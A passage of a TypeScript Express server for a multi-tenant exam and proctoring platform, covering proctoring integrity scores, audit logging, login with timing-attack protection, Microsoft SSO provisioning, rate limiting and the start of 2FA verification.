import express from "express";
import { PDFDocument, StandardFonts } from "pdf-lib";
import type { Request, Response } from "express";
import cookieParser from "cookie-parser";
import { compareLoginPassword } from "./login-passwords.ts";
import bcrypt from "bcryptjs";
import { nanoid } from "nanoid";
import path from "node:path";
import fs from "node:fs";
import os from "node:os";
import { fileURLToPath } from "node:url";
import { createHmac, createHash, randomBytes } from "node:crypto";
import { mapLimit } from "./pool.ts";
import { groupBy, newestFirst } from "./group.ts";
import { createTtlCache } from "./ttlCache.ts";
import { db, initDb, claimInstanceLock, releaseInstanceLock, hasInstanceConflict, snapshotStore, proctorStore, answerStore, auditStore, superAdminAuditStore, emailStore, geofenceStore, reliabilityStore, reliabilityRollupStore, mediaAssetStore, exportTenantData, deleteTenantData, type Schema } from "./db.ts";
import { currentTenantId, tenantExams, getOrgSettings, effectiveBrandColor } from "./tenant.ts";
import { sendMail, mailerStatus, verifySmtp, buildHtml, ctaButton, esc } from "./mailer.ts";
import { microsoftConfig, beginMicrosoftSignIn, readSignInTxn, clearSignInTxn, exchangeMicrosoftCode, verifyMicrosoftIdToken, emailInDomains, pickSsoSchool } from "./sso.ts";
import { renderEmailTemplate, EMAIL_TEMPLATE_DEFS } from "./emailTemplates.ts";
import { buildExamsOverview } from "./examsOverview.ts";
import { placeStudentsInClasses, addStudentToClass, removeFromClassNamed, classKey } from "./autoClass.ts";
import { isStaleAnswer, trustedStamp } from "./answerOrder.ts";
import { decideIntake } from "./answerIntake.ts";
import { parseCsvRows } from "../shared/csv.ts";
import { inStartGrace, isStartGraceType, START_GRACE_NOTE } from "../shared/startGrace.ts";
import { isMobileUserAgent, MOBILE_EXAM_BLOCKED_MESSAGE } from "../shared/mobileDevice.ts";
import { sendSms, smsEnabled, smsStatus, recentSms } from "./sms.ts";
import {
  clearSession, currentUser, issueSession, requireAuth, requireRole, requireRoles, toSafeUser,
  issuePending2fa, pending2faUserId, clearPending2fa, requirePermission, resolvePermissions,
  resolveCustomRolePermissions, permissionOverreach, passwordSetupToken, verifyPasswordSetupToken, passwordResetToken, verifyPasswordResetToken,
  currentImpersonatorId, currentSessionId, deliveryToken, verifyDeliveryToken,
} from "./auth.ts";
import {
  issueSuperAdminSession, currentSuperAdmin, requireSuperAdmin, requireSuperAdminOwner, clearSuperAdminSession, toSafeSuperAdmin,
  issuePendingSuperAdmin2fa, pendingSuperAdmin2faId, clearPendingSuperAdmin2fa, currentSuperAdminSessionId,
} from "./superAdminAuth.ts";
import { listSessions, revokeSession, revokeAllSessions, pruneAuthSessions } from "./sessions.ts";
import { notifyAllTenantAdmins, notifyAllSuperAdmins, listNotificationsFor, markNotificationRead } from "./notifications.ts";
import { generateSecret, verifyTotp, verifyTotpStep, otpauthUrl, generateBackupCodes } from "./totp.ts";
import { tryEvalExpr } from "../shared/expr.ts";
import { env, assertProductionEnv, BCRYPT_COST } from "./env.ts";
import { securityHeaders, permissionsPolicy, sameOriginGuard, authLimiter, apiLimiter, twoFaLimiter, superAdminTwoFaLimiter, superAdminAuthLimiter, loginFailureLimiter, superAdminFailureLimiter, tenantRequestLimiter, assertSafeWebhookUrl, postWebhook, isMaintenanceExempt } from "./security.ts";
import { examForStudent } from "./examPublic.ts";
import { logger, httpLogger } from "./logger.ts";
import { encryptString, decryptString, encryptionEnabled } from "./crypto.ts";
import { scheduleRetention, stopRetention } from "./retention.ts";
import { scheduleBackup, stopBackup, runBackup, backupStatus } from "./backup.ts";
import {
  reliabilityMiddleware, scheduleReliability, stopReliability, runHealthCheckSweep, recordJobRun, getLiveMetrics,
  listIncidents, getIncident, manuallyResolveIncident, jobStatuses, toPublicIncident, subsystemLabel, type ReliabilityDeps,
} from "./reliability.ts";
import { classifyStatus, aggregateDailyRollup, computeReliabilityScore, DEFAULT_STATUS_THRESHOLDS } from "../shared/reliability.ts";
import { validate } from "./validate.ts";
import {
  loginSchema, teamCreateSchema, passwordChangeSchema, passwordResetSchema, twoFaCodeSchema, twoFaDisableSchema,
  customRoleCreateSchema, customRoleUpdateSchema, roleAssignSchema, passwordSetupSchema, forgotPasswordSchema, superAdminCreateSchema, tenantCreateSchema,
  planCreateSchema, planUpdateSchema, licenseKeyCreateSchema, licenseKeyRedeemSchema, maintenanceWindowCreateSchema, brandingUpdateSchema,
  tenantRequestCreateSchema, tenantRequestApproveSchema, tenantRequestRejectSchema,
} from "./schemas.ts";
import { verifyLockedBrowser } from "./lockedBrowser.ts";
import { nextStreak, displayStreak } from "./streak.ts";
import { studentCanSeeBook, studentsInScope, ratingSummary, audiencesFor } from "./library.ts";
import { looksLikeMarkupOrScript } from "./uploads.ts";
import { shuffle, chooseQuestionIds, deadlineMs } from "./exam-delivery.ts";
import { runCode, CODE_LANGUAGES } from "./code-runner.ts";
import { gradeOne, parseMultiValue, rubricTotal, lateSyncEligible } from "./grading.ts";
import { applyCurve, letterFor, cleanBands } from "../shared/grades.ts";
import { nearestGeofence, graceExpired, graceSecondsRemaining } from "../shared/geo.ts";
import type { GeofenceLog } from "../shared/types.ts";
import { aiEnabled, assessDifficulty, narrateTrend } from "./ai.ts";

// Role groups for endpoint access. Staff = all back-office roles; graders = admin + facilitator.
const STAFF: ("admin" | "facilitator" | "proctor")[] = ["admin", "facilitator", "proctor"];
const GRADERS: ("admin" | "facilitator")[] = ["admin", "facilitator"];
import type {
  Answer, Attempt, Certificate, Exam, ExamListItem, ProctorEvent, PublicQuestion, Question, Registration, RubricCriterion, RegradeRequest, WebhookEvent,
  Book, BookGenre, ReadingProgress, ResourceType, ResourceDifficulty, ResourceVersion, ResourceBookmark, ResourceRating, ResourceDownloadLog, User,
  LearningStructureMode, AnnouncementRead, CustomRole, ReliabilitySubsystemKey, ReliabilityIncident, MediaAsset,
  SuperAdminSummary, SuperAdmin, SupportTicket, Tenant, OrgSettings, Plan, LicenseKey, MaintenanceWindow, TenantRequest, SsoRosterEntry,
} from "../shared/types.ts";
import { PERMISSIONS, PERMISSION_KEYS, isPermissionKey, SYSTEM_ROLE_PERMISSIONS, systemParentId, parseSystemParentId, type PermissionKey } from "../shared/permissions.ts";
import {
  DEFAULT_LOCKDOWN, WEBHOOK_EVENTS, PROCTOR_EVENT_TYPES, BOOK_GENRES, RESOURCE_TYPES, RESOURCE_DIFFICULTIES,
  LEARNING_STRUCTURE_MODES, DEFAULT_LEARNING_STRUCTURE, RELIABILITY_SUBSYSTEMS,
} from "../shared/types.ts";

/** Per-severity weight deducted from the integrity score for each logged violation. */
const SEVERITY_WEIGHT: Record<string, number> = { high: 12, warning: 5, info: 0 };

/** Number of non-informational (flagged) events. */
function flaggedCount(events: ProctorEvent[]): number {
  return events.filter((e) => e.severity !== "info").length;
}

/** Only unmarked historical rows are subject to the old teardown heuristic. */
function isLegacyTeardownFlag(event: ProctorEvent, cutoff: number): boolean {
  return event.type === "fullscreen_exit" && !event.recordedDuringAttempt && new Date(event.at).getTime() >= cutoff;
}

function cleanEvents(events: ProctorEvent[], submittedAt?: string | null): ProctorEvent[] {
  if (!submittedAt) return events;
  const cutoff = new Date(submittedAt).getTime() - 2000;
  return events.filter((event) => !isLegacyTeardownFlag(event, cutoff));
}

/** Live integrity score: 100 minus weighted deductions for logged violations. */
function scoreOf(events: ProctorEvent[]): number {
  let score = 100;
  for (const e of events) score -= SEVERITY_WEIGHT[e.severity] ?? 0;
  return Math.max(0, score);
}

/** Transparent breakdown of how the integrity score was reached, grouped by event type. */
function breakdownOf(events: ProctorEvent[]) {
  const groups = new Map<string, { type: string; severity: string; count: number; weight: number; deducted: number }>();
  for (const e of events) {
    const weight = SEVERITY_WEIGHT[e.severity] ?? 0;
    const g = groups.get(e.type) ?? { type: e.type, severity: e.severity, count: 0, weight, deducted: 0 };
    g.count += 1;
    g.deducted += weight;
    // Surface the most serious severity seen for this type.
    if ((SEVERITY_WEIGHT[e.severity] ?? 0) > (SEVERITY_WEIGHT[g.severity] ?? 0)) g.severity = e.severity;
    groups.set(e.type, g);
  }
  const deductions = [...groups.values()].sort((a, b) => b.deducted - a.deducted);
  const totalDeducted = deductions.reduce((s, d) => s + d.deducted, 0);
  return { base: 100, score: Math.max(0, 100 - totalDeducted), totalDeducted, deductions };
}

/** Most recent webcam frame for an attempt (queried directly, not mirrored). */
async function latestSnapshot(attemptId: string): Promise<string | null> {
  const latest = await snapshotStore.latest(attemptId);
  return latest ? (decryptString(latest.dataUrl) ?? null) : null;
}

/** Stable anonymized candidate label for double-blind grading. */
function anonLabel(attemptId: string) { return `Candidate #${attemptId.slice(-4).toUpperCase()}`; }
/** True when this attempt's identity should be hidden from graders (anonymous exam, not yet released). */
function isAnonymized(attempt: Attempt, exam: Exam | undefined): boolean {
  return !!exam?.anonymousGrading && attempt.gradingStatus !== "released";
}

/** Record an administrative action to the audit trail. */
async function recordAudit(req: Request, action: string, target: string) {
  const u = currentUser(req);
  // If this request is running inside a Super Admin "log in as" session, stamp
  // who was actually driving it — the tenant's own audit log should show that
  // transparently, not read as if the impersonated admin did it themselves.
  const impId = currentImpersonatorId(req);
  const viaImpersonation = impId ? db.data!.superAdmins.find((s) => s.id === impId)?.name : undefined;
  const log = { id: nanoid(10), at: now(), tenantId: u?.tenantId, actorId: u?.id ?? "system", actorName: u?.name ?? "System", action, target, viaImpersonation };
  await auditStore.add(log);
}

/** Record an authentication event (failed login / failed 2FA) where there's no
 *  session yet — the "actor" is the claimed email itself, not currentUser(req).
 *  Resolves the tenant from whichever account (if any) matches that email, so
 *  a school's admin can still see failed attempts against their own accounts
 *  in their own tenant-scoped audit view. */
async function recordAuthAudit(req: Request, action: string, email: string) {
  const matchedUser = db.data!.users.find((u) => u.email.toLowerCase() === email.toLowerCase());
  const log = {
    id: nanoid(10), at: now(), tenantId: matchedUser?.tenantId, actorId: email.toLowerCase(), actorName: email,
    action, target: `from ${req.ip ?? "unknown IP"}`,
  };
  await auditStore.add(log);
}

/** Super Admin equivalents of the two helpers above — write to
 *  superAdminAuditStore (its own hash chain, own table), never auditStore, so
 *  platform-operator activity never appears in a tenant's own /admin/audit-logs. */
async function recordSuperAdminAudit(req: Request, action: string, target: string) {
  const s = currentSuperAdmin(req);
  const log = { id: nanoid(10), at: now(), actorId: s?.id ?? "system", actorName: s?.name ?? "System", action, target };
  await superAdminAuditStore.add(log);
}
async function recordSuperAdminAuthAudit(req: Request, action: string, email: string) {
  const log = {
    id: nanoid(10), at: now(), actorId: email.toLowerCase(), actorName: email,
    action, target: `from ${req.ip ?? "unknown IP"}`,
  };
  await superAdminAuditStore.add(log);
}

/** Fingerprint a device from IP + user agent — coarse but sufficient to notice
 *  "this account just signed in somewhere it hasn't before". Never the raw IP
 *  itself (minimizes what's persisted), and no third-party geolocation lookup
 *  is involved, so no user IP is ever shared outside this server. */
function deviceFingerprint(req: Request): string {
  return createHash("sha256").update(`${req.ip ?? ""}|${req.get("user-agent") ?? ""}`).digest("hex").slice(0, 24);
}

/** After a successful login, email the account holder if this device/IP combo
 *  hasn't signed in before. Always sent (not gated by notificationPrefs) —
 *  security alerts aren't a routine content preference. Best-effort: a mail
 *  failure never blocks or fails the login itself. */
async function checkNewDeviceAndAlert(req: Request, user: User) {
  const fp = deviceFingerprint(req);
  const known = user.knownDevices ?? [];
  if (known.some((d) => d.fingerprint === fp)) {
    const entry = known.find((d) => d.fingerprint === fp)!;
    entry.lastSeenAt = now();
    await db.upsert("users", user);
    return;
  }
  user.knownDevices = [{ fingerprint: fp, lastSeenAt: now() }, ...known].slice(0, 10);
  await db.upsert("users", user);
  const when = new Date().toLocaleString("en-US", { dateStyle: "medium", timeStyle: "short" });
  const ip = req.ip ?? "an unknown address";
  const ua = req.get("user-agent") ?? "an unrecognized browser";
  const tpl = renderEmailTemplate("auth.new_signin", { name: user.name });
  const text = `Hi ${user.name},\n\n${tpl.introText}\n\nWhen: ${when}\nIP address: ${ip}\nDevice: ${ua}\n\nIf this was you, no action is needed. If you don't recognize this sign-in, change your password immediately and contact your administrator.\n\n— Oriole`;
  const html = buildHtml(
    `<p style="margin:0 0 12px;font-size:15px;color:#111827"><strong>Hi ${esc(user.name)},</strong></p>
     <p style="margin:0 0 16px">${tpl.introHtml}</p>
     <table role="presentation" cellpadding="0" cellspacing="0" style="background:#f9fafb;border:1px solid #e5e7eb;border-radius:6px;padding:14px 18px;margin:0 0 20px;width:100%">
       <tr><td style="font-size:13px;color:#6b7280;padding-bottom:4px">When</td></tr>
       <tr><td style="font-size:15px;font-weight:700;color:#111827;padding-bottom:12px">${esc(when)}</td></tr>
       <tr><td style="font-size:13px;color:#6b7280;padding-bottom:4px">IP address</td></tr>
       <tr><td style="font-size:15px;font-weight:700;color:#111827;padding-bottom:12px">${esc(ip)}</td></tr>
       <tr><td style="font-size:13px;color:#6b7280;padding-bottom:4px">Device</td></tr>
       <tr><td style="font-size:14px;color:#111827">${esc(ua)}</td></tr>
     </table>
     <p style="margin:0;font-size:13px;color:#6b7280">If this was you, no action is needed. If you don't recognize this sign-in, change your password immediately and contact your administrator.</p>`,
    user.email,
  );
  try { await sendMail(user.email, tpl.subject, text, html); } catch { /* best-effort */ }
}

// Replaces the old "here's your temporary password" email. Putting a real
// password in an email body, labeled and sitting next to a login link, is
// close enough to a phishing template that mail providers (Microsoft 365 /
// Google Workspace for Education especially) routinely spam-filter it. This
// sends a signed, single-purpose, 72h-expiring link instead — the student
// picks their own password on a page they land on directly, and no password
// (temporary or otherwise) ever travels through email at all.
function setupLinkEmail(name: string, email: string, setupUrl: string) {
  const tpl = renderEmailTemplate("account.setup_link", { name });
  const text =
    `Hi ${name},\n\n${tpl.introText}:\n\n${setupUrl}\n\n` +
    `This link works once and expires in 72 hours.\n\n— Oriole`;
  const html = buildHtml(
    `<p style="margin:0 0 12px;font-size:15px;color:#111827"><strong>Hi ${esc(name)},</strong></p>
     <p style="margin:0 0 16px">${tpl.introHtml}</p>
     ${ctaButton("Set my password", setupUrl)}
     <p style="margin:16px 0 0;font-size:13px;color:#6b7280">This link works once and expires in 72 hours.</p>`,
    email,
  );
  return { subject: tpl.subject, text, html };
}

const app = express();
app.set("trust proxy", 1); // correct client IPs behind a load balancer (rate limiting, secure cookies)

// Force HTTPS in production. cPanel/LiteSpeed terminates SSL and proxies to us
// over http internally; the real client scheme is in x-forwarded-proto. Without
// this, a visitor on http:// silently loses the Secure session cookie → "login
// works but refresh logs me out" and authenticated API calls 401.
app.use((req, res, next) => {
  if (env.isProd && req.headers["x-forwarded-proto"] === "http") {
    return res.redirect(308, `https://${req.headers.host}${req.originalUrl}`);
  }
  next();
});

app.use((req, res, next) => {
  if (hasInstanceConflict() && req.path !== "/api/health" && req.path !== "/api/ready") {
    return res.status(503).json({ error: "This process lost its database instance lock." });
  }
  next();
});
app.use(httpLogger); // structured request/response logging
app.use(reliabilityMiddleware); // Status & Reliability Center — real per-request latency/error instrumentation
app.use(securityHeaders); // helmet security headers
app.use(permissionsPolicy); // explicitly allow geolocation/camera/microphone for our own origin
// Library book uploads (PDF documents) need more headroom than the global
// 2mb cap. Mounted BEFORE the global parser so it wins for this one path —
// body-parser is a no-op on a second pass once the body is already parsed.
app.use("/api/admin/books", express.json({ limit: "25mb" }));
app.use(express.json({ limit: "2mb" })); // webcam snapshots / verification photos
app.use(cookieParser());
app.use("/api", sameOriginGuard); // CSRF: refuse cross-site state-changing requests (see security.ts)
app.use("/api/auth/login", loginFailureLimiter); // failed sign-ins per IP: stops one computer trying one password across many accounts
app.use("/api/auth/login", authLimiter); // brute-force protection on credentials
app.use("/api/auth/signup", authLimiter);
app.use("/api/auth/setup-password", authLimiter); // same class of endpoint — public, unauthenticated, worth capping
app.use("/api/auth/forgot-password", authLimiter); // public + triggers outbound mail — must not be a spam cannon
app.use("/api/auth/reset-password", authLimiter);
app.use("/api/auth/2fa/verify", twoFaLimiter); // brute-force protection on 2FA codes / backup codes
app.use("/api/super-admin/auth/login", superAdminFailureLimiter);
app.use("/api/super-admin/auth/login", superAdminAuthLimiter); // own bucket — see security.ts
app.use("/api", apiLimiter); // global API rate limit
// Never let a proxy/browser cache API responses — a cached /auth/me (user:null)
// would log users out on refresh, and stale data would mask updates.
app.use("/api", (_req, res, next) => { res.setHeader("Cache-Control", "no-store"); next(); });
// Remember when each open exam attempt's page last talked to the server (only before its deadline) — late recovery of saved
// answers needs to know whether the student was really cut off (see lateRecovery.ts).
app.use("/api/attempts/:id", (req, _res, next) => {
  try {
    const user = currentUser(req);
    const attempt = user ? db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id) : undefined;
    if (attempt) noteContact(attempt);
  } catch { /* never hold a request up over this */ }
  next();
});
// Maintenance-mode gate — real enforcement (503s every tenant-facing route),
// not a cosmetic banner. See PlatformMaintenance's doc comment (shared/types.ts)
// and isMaintenanceExempt (server/security.ts) for the always-reachable paths.
app.use("/api", (req, res, next) => {
  // req.path is relative to the "/api" mount point (Express strips it), but
  // isMaintenanceExempt's contract is full paths like "/api/super-admin/..." —
  // req.originalUrl keeps the real prefix (and req.path would silently pass
  // "/super-admin/..." as if it started with "/api/status", which it doesn't).
  if (isMaintenanceExempt(req.originalUrl.split("?")[0])) return next();
  const m = db.data?.maintenance.find((r) => r.id === "platform");
  if (!m?.enabled) return next();
  res.status(503).json({ error: m.message || "The platform is temporarily down for maintenance. Please check back shortly.", maintenance: true });
});

const PORT = env.port;
const now = () => new Date().toISOString();

// In production, serve the built single-page app from the same origin.
// Gated on env.isProd (not just the folder existing) — a `dist/` left over
// from a local `npm run build` (e.g. while preparing a deploy) would
// otherwise make dev mode silently serve that stale build's hashed assets
// forever instead of Vite's live dev bundle, with no error to explain why
// changes stop showing up.
const __dirname = path.dirname(fileURLToPath(import.meta.url));
const distDir = path.join(__dirname, "..", "dist");
const servingSpa = env.isProd && fs.existsSync(distDir);
if (servingSpa) {
  // Hashed assets (e.g. /assets/index-ABC123.js) are content-addressed — cache
  // them forever. index.html must NEVER be cached, or browsers keep loading an
  // old build (pointing at stale bundles) after a redeploy.
  app.use(express.static(distDir, {
    index: false,
    setHeaders: (res, filePath) => {
      if (filePath.includes(`${path.sep}assets${path.sep}`)) {
        res.setHeader("Cache-Control", "public, max-age=31536000, immutable");
      } else {
        res.setHeader("Cache-Control", "no-cache, no-store, must-revalidate");
      }
    },
  }));
}

// ---------------------------------------------------------------- AUTH
// Constant-time filler for a bcrypt.compare when no matching account exists — its
// hash is fixed and unrelated to any real user, so it's never actually satisfied,
// only used to burn the same CPU time a real comparison would.
const DUMMY_BCRYPT_HASH = bcrypt.hashSync("orcalis-timing-guard", BCRYPT_COST);

/** Transparently upgrade an existing account's hash to the current BCRYPT_COST
 *  once we have the plaintext in hand (right after a successful compare) — a
 *  hash's cost is baked into the hash string itself, so lowering BCRYPT_COST
 *  only speeds up brand-new hashes unless old ones get re-hashed like this. */
async function rehashIfNeeded(user: User, plaintext: string): Promise<void> {
  if (bcrypt.getRounds(user.passwordHash) === BCRYPT_COST) return;
  user.passwordHash = await bcrypt.hash(plaintext, BCRYPT_COST);
  await db.upsert("users", user);
}

app.post("/api/auth/login", validate(loginSchema), async (req, res) => {
  const { email, password, remember, portal } = req.body as { email: string; password: string; remember?: boolean; portal?: "student" | "staff" };
  const user = db.data!.users.find((u) => u.email.toLowerCase() === String(email).toLowerCase());
  // Password checks run on worker threads so exam requests can proceed during a login burst.
  // Always run a bcrypt comparison, even when the email doesn't exist — otherwise
  // a nonexistent-email request short-circuits before ever calling bcrypt while a
  // wrong-password request takes ~100ms, letting an attacker measure response
  // time to enumerate which emails have accounts (CWE-208 timing side-channel).
  let passwordOk: boolean;
  try {
    passwordOk = await compareLoginPassword(String(password), user?.passwordHash ?? DUMMY_BCRYPT_HASH);
  } catch {
    return res.status(503).json({ error: "Sign-in is temporarily busy. Please retry shortly." });
  }
  if (!user || !passwordOk) {
    await recordAuthAudit(req, "auth.login_failed", String(email));
    return res.status(401).json({ error: "Invalid email or password." });
  }
  // A suspended school's accounts can't sign in at all — checked after password
  // verification (not before) so a wrong-password attempt against a suspended
  // tenant still takes the same ~100ms as any other, giving nothing away via timing.
  if (user.tenantId && db.data!.tenants.find((t) => t.id === user.tenantId)?.status === "suspended") {
    await recordAuthAudit(req, "auth.login_blocked_suspended", String(email));
    return res.status(403).json({ error: "This school's account has been suspended. Contact your platform administrator." });
  }
  // Same shape as the suspension gate above, checked in the same place —
  // a trial school that never converted to a paid plan loses access once
  // its 7-day window closes, same real enforcement as a suspended school.
  const loginTenant = user.tenantId ? db.data!.tenants.find((t) => t.id === user.tenantId) : null;
  if (loginTenant?.licenseStatus === "trial" && loginTenant.licenseExpiresAt && new Date(loginTenant.licenseExpiresAt).getTime() < Date.now()) {
    await recordAuthAudit(req, "auth.login_blocked_trial_expired", String(email));
    return res.status(403).json({ error: "Your 7-day trial has ended. Contact your platform administrator to upgrade to a paid plan." });
  }
  // Two doors, one per audience: students sign in at /portal (portal: "student"),
  // everyone else at /login (the default). Enforced here, not just in the UI, so
  // a student can't reach their panel through the staff page — or vice versa.
  // Checked only after the password is verified, so it never reveals which
  // emails exist or what role they hold to someone who doesn't know the password.
  const isStudent = user.role === "candidate";
  if (portal === "student" ? !isStudent : isStudent) {
    await recordAuthAudit(req, "auth.login_wrong_portal", String(email));
    return res.status(403).json({
      error: isStudent
        ? "Students sign in through the student portal. Please use your portal link."
        : "This page is for students. Staff, please use the staff sign-in.",
      portal: isStudent ? "/portal" : "/login",
    });
  }
  // Fire-and-forget: don't add hashing latency to this response, especially
  // under a login-storm where speed matters most.
  rehashIfNeeded(user, String(password)).catch(() => { /* best-effort */ });
  // If 2FA is on, don't issue the session yet — set a short-lived challenge cookie
  // and ask the client for the authenticator code.
  if (user.twoFactorEnabled && user.twoFactorSecret) {
    issuePending2fa(res, user.id);
    return res.json({ twoFactorRequired: true });
  }
  await issueSession(req, res, user, { remember });
  // Fire-and-forget, same reasoning as rehashIfNeeded above: this can involve a
  // real outbound SMTP send (new-device email), which must never add latency to
  // the login response — a burst of first-time logins (e.g. exam-day check-in)
  // would otherwise queue behind the mail transport's connection pool and stall.
  checkNewDeviceAndAlert(req, user).catch(() => { /* best-effort */ });
  res.json({ user: toSafeUser(user), brandColor: effectiveBrandColor(user.tenantId ?? null) });
});

// ── Microsoft SSO (student portal only) ───────────────────────────────────────
// Signs in student accounts. First sign-in matches the Microsoft account's email to the student's
// email and links it (ssoSubject); from then on only that Microsoft identity works for the account.
// If there is no such student, one is created ONLY when the school switched on auto-create in
// Admin > Settings (ssoAutoProvision). That can be narrowed to an email-domain list and/or an uploaded
// roster, and it respects the plan's student limit. The school is SSO_DEFAULT_TENANT_ID, or else the
// school that switched auto-create on (see pickSsoSchool). Guest addresses (#EXT#) are never auto-created. Staff accounts are refused, same as
// the password door. Microsoft handles any MFA, so the app's own 2FA step is not repeated.
app.get("/api/auth/sso/config", (_req, res) => res.json({ microsoft: !!microsoftConfig() }));

app.get("/api/auth/sso/microsoft/start", (_req, res) => {
  const cfg = microsoftConfig();
  if (!cfg) return res.redirect("/portal?sso_error=unavailable");
  res.redirect(beginMicrosoftSignIn(res, cfg));
});

app.get("/api/auth/sso/microsoft/callback", async (req, res) => {
  const fail = (code: string) => { clearSignInTxn(res); res.redirect(`/portal?sso_error=${code}`); };
  const cfg = microsoftConfig();
  if (!cfg) return fail("unavailable");
  const txn = readSignInTxn(req);
  const { code, state, error } = req.query as Record<string, string | undefined>;
  if (error) return fail(error === "access_denied" ? "cancelled" : "failed");
  if (!txn || !code || !state || state !== txn.state) return fail("expired");
  try {
    const who = await verifyMicrosoftIdToken(cfg, await exchangeMicrosoftCode(cfg, code, txn.verifier), txn.nonce);
    const users = db.data!.users;
    let user = users.find((u) => u.ssoSubject === who.subject) ?? users.find((u) => !u.ssoSubject && u.email.toLowerCase() === who.email);

    // Auto-provision a new user if none exists and the feature is enabled
    if (!user) {
      // Which school gets the new student: SSO_DEFAULT_TENANT_ID if set, otherwise the school that switched
      // auto-create on (several → the one whose domain list matches). A platform can hold other schools,
      // demo or test ones included, so "the only active school" is not a safe way to choose.
      let targetTenantId: string | null = env.ssoDefaultTenantId;
      if (!targetTenantId) {
        const schools = db.data!.tenants.filter((t) => t.status === "active").flatMap((t) => {
          const s = db.data!.settings.find((x) => x.id === t.id);
          return s?.ssoAutoProvision ? [{ id: t.id, domains: (s.ssoAllowedDomains ?? []).map((d) => d.toLowerCase().trim().replace(/^@/, "")) }] : [];
        });
        const pick = pickSsoSchool(who.email, schools);
        if ("id" in pick) targetTenantId = pick.id;
        else if (pick.error === "ambiguous") {
          logger.warn({ email: who.email, schools: schools.length }, "Microsoft SSO: several schools have auto-create on and the email domain doesn't pick one — set SSO_DEFAULT_TENANT_ID");
          await recordAuthAudit(req, "auth.sso_no_account", who.email);
          return fail("no_school");
        }
      }
      if (!targetTenantId) { await recordAuthAudit(req, "auth.sso_no_account", who.email); return fail("no_account"); }

      // Check if the tenant allows auto-provisioning
      let orgSettings: OrgSettings | null = null;
      try { orgSettings = getOrgSettings(targetTenantId); } catch { /* no settings row */ }
      if (!orgSettings?.ssoAutoProvision) { await recordAuthAudit(req, "auth.sso_no_account", who.email); return fail("no_account"); }

      // Domain restrictions, if configured. Guests invited into the school's directory (outside emails)
      // carry "#EXT#" in their address and are never auto-created, with or without a domain list.
      const allowed = (orgSettings.ssoAllowedDomains ?? []).map((d) => d.toLowerCase().trim().replace(/^@/, "")).filter(Boolean);
      if (who.email.includes("#ext#") || (allowed.length > 0 && !emailInDomains(who.email, allowed))) {
        await recordAuthAudit(req, "auth.sso_domain_blocked", who.email);
        return fail("domain_blocked");
      }

      // Check roster restrictions if enabled and get profile data
      let rosterEntry: SsoRosterEntry | undefined;
      if (orgSettings.ssoRosterEnabled && orgSettings.ssoRoster?.length) {
        rosterEntry = orgSettings.ssoRoster.find((r) => r.email === who.email.toLowerCase());
        if (!rosterEntry) {
          await recordAuthAudit(req, "auth.sso_not_in_roster", who.email);
          return fail("not_in_roster");
        }
      }

      // Check tenant status
      const tenant = db.data!.tenants.find((t) => t.id === targetTenantId);
      const trialOver = tenant?.licenseStatus === "trial" && !!tenant.licenseExpiresAt && new Date(tenant.licenseExpiresAt).getTime() < Date.now();
      if (tenant?.status === "suspended" || trialOver) { await recordAuthAudit(req, "auth.sso_blocked_tenant", who.email); return fail("blocked"); }

      // The plan's student limit applies here too, same as every other way a student account is created
      if (checkUsageLimit(targetTenantId, "students")) { await recordAuthAudit(req, "auth.sso_student_limit", who.email); return fail("limit"); }

      // Build full name from roster data or fallback to Microsoft name
      const buildName = () => {
        if (rosterEntry?.firstName || rosterEntry?.lastName) {
          const parts = [rosterEntry.firstName, rosterEntry.middleName, rosterEntry.lastName].filter(Boolean);
          return parts.join(" ") || who.name || who.email.split("@")[0];
        }
        return who.name || who.email.split("@")[0];
      };

      // Create the new user with roster profile data
      user = {
        id: nanoid(),
        tenantId: targetTenantId,
        email: who.email,
        name: buildName(),
        role: "candidate",
        passwordHash: "", // SSO users don't have a password
        ssoSubject: who.subject,
        // Profile fields from roster
        gender: rosterEntry?.gender || undefined,
        studentClass: rosterEntry?.studentClass || undefined,
      };
      // Store studentId in a way the app expects (check if there's a studentRef or similar field)
      // For now we'll use a custom approach - the studentId can be stored and shown in profile
      await db.insert("users", user); // insert, not upsert: the new student must also join the in-memory mirror, or their session is refused
      await autoPlaceInClasses(targetTenantId, [user]); // their class from the roster: made if it doesn't exist yet, and they join it
      await recordAuthAudit(req, "auth.sso_provisioned", who.email);
      logger.info({ email: who.email, tenantId: targetTenantId, rosterMatch: !!rosterEntry }, "Auto-provisioned new user via Microsoft SSO");
    } else {
      // Existing user flow
      const existingUser = user; // Capture for type narrowing in callbacks
      if (existingUser.role !== "candidate") { await recordAuthAudit(req, "auth.login_wrong_portal", existingUser.email); return fail("staff"); }
      const tenant = existingUser.tenantId ? db.data!.tenants.find((t) => t.id === existingUser.tenantId) : null;
      const trialOver = tenant?.licenseStatus === "trial" && !!tenant.licenseExpiresAt && new Date(tenant.licenseExpiresAt).getTime() < Date.now();
      if (tenant?.status === "suspended" || trialOver) { await recordAuthAudit(req, "auth.sso_blocked_tenant", existingUser.email); return fail("blocked"); }
      if (!existingUser.ssoSubject || existingUser.mustChangePassword) {
        existingUser.ssoSubject = who.subject;
        existingUser.mustChangePassword = false; // they sign in with Microsoft; there is no password for them to choose
        await db.upsert("users", existingUser);
      }
    }

    clearSignInTxn(res);
    await issueSession(req, res, user);
    checkNewDeviceAndAlert(req, user).catch(() => { /* best-effort */ });
    await recordAuthAudit(req, "auth.sso_login", user.email);
    res.redirect("/portal");
  } catch (e) {
    logger.warn({ err: (e as Error).message }, "Microsoft SSO sign-in failed");
    fail("failed");
  }
});

// Step 2 of a 2FA login: verify the authenticator code (or a backup code).
app.post("/api/auth/2fa/verify", validate(twoFaCodeSchema), async (req, res) => {
  const uid = pending2faUserId(req);
  if (!uid) return res.status(401).json({ error: "Your sign-in session expired. Please log in again." });
  const user = db.data!.users.find((u) => u.id === uid);
  if (!user || !user.twoFactorEnabled || !user.twoFactorSecret) {
    clearPending2fa(res);
    return res.status(400).json({ error: "Two-factor authentication is not set up." });
  }
  const code = String(req.body?.code ?? "").trim();
  // Replay guard: a TOTP code is valid for its whole ±30s window, so without
  // tracking which step was last accepted, a code observed/captured once (over
  // someone's shoulder, in a screen share, on an insecure network) could be
  // reused a second time before it naturally expires. Reject a step at or
  // before the last one this account already consumed.
  const step = verifyTotpStep(decryptString(user.twoFactorSecret) ?? "", code);
  let ok = step !== null && step > (user.twoFactorLastStep ?? -1);
  if (ok) {
    user.twoFactorLastStep = step;
    await db.upsert("users", user);
  }
  // Fall back to a one-time backup code (consumed on use).
  if (!ok && user.twoFactorBackupCodes?.length) {
